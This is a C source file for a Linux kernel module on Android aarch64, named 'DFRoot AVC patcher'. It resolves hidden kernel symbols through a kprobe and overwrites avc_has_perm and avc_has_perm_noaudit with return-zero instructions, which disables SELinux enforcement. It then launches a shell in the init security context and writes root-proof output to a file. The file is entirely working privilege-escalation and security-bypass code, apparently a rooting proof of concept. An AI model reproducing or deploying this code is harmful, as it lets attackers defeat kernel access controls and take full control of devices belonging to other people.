#include <linux/module.h>
#include <linux/init.h>
#include <linux/kprobes.h>
#include <linux/kmod.h>

typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
typedef void *(*umh_setup_t)(const char *path, char **argv, char **envp, gfp_t gfp,
                             void *init, void *cleanup, void *data);
typedef int (*umh_exec_t)(void *info, int wait);
typedef int (*insn_patch_t)(void *addrs[], u32 insns[], int cnt);

static insn_patch_t insn_patch_text;

static __nocfi void patch_ret0(void *fn)
{
    void *addrs[3];
    u32 insns[3];

    addrs[0] = fn;
    addrs[1] = (u8 *)fn + 4;
    addrs[2] = (u8 *)fn + 8;
    insns[0] = 0xD503245F;
    insns[1] = 0xD2800000;
    insns[2] = 0xD65F03C0;
    if (insn_patch_text(addrs, insns, 3))
        pr_warn("patcher: patch failed at %px\n", fn);
}

static int __init patcher_init(void)
{
    struct kprobe kp = { .symbol_name = "kallsyms_lookup_name" };
    kallsyms_lookup_name_t lookup;
    umh_setup_t setup;
    umh_exec_t exec;
    void *info;
    void *avc, *avc_noaudit;
    static const char sh[] = "/system/bin/sh";
    static char *argv[] = { (char *)sh, "-c",
        "touch /dev/dfm0; echo -n 'u:r:init:s0' > /proc/self/attr/exec; "
        "exec /system/bin/sh -c 'id > /dev/dfroot_root_proof; "
        "getenforce >> /dev/dfroot_root_proof'", NULL };
    static char *envp[] = { "PATH=/system/bin", NULL };

    if (register_kprobe(&kp) < 0)
        return -EINVAL;
    lookup = (kallsyms_lookup_name_t)kp.addr;
    unregister_kprobe(&kp);

    insn_patch_text = (insn_patch_t)lookup("aarch64_insn_patch_text");
    if (!insn_patch_text)
        return -EINVAL;
    avc = (void *)lookup("avc_has_perm");
    avc_noaudit = (void *)lookup("avc_has_perm_noaudit");
    if (avc)
        patch_ret0(avc);
    if (avc_noaudit)
        patch_ret0(avc_noaudit);

    setup = (umh_setup_t)lookup("call_usermodehelper_setup");
    exec = (umh_exec_t)lookup("call_usermodehelper_exec");
    if (!setup || !exec)
        return 0;
    info = setup(sh, argv, envp, GFP_KERNEL, NULL, NULL, NULL);
    if (info) {
        ((struct subprocess_info *)info)->path = sh;
        exec(info, UMH_WAIT_EXEC);
    }
    return 0;
}

static void __exit patcher_exit(void)
{
}

module_init(patcher_init);
module_exit(patcher_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("DFRoot AVC patcher");
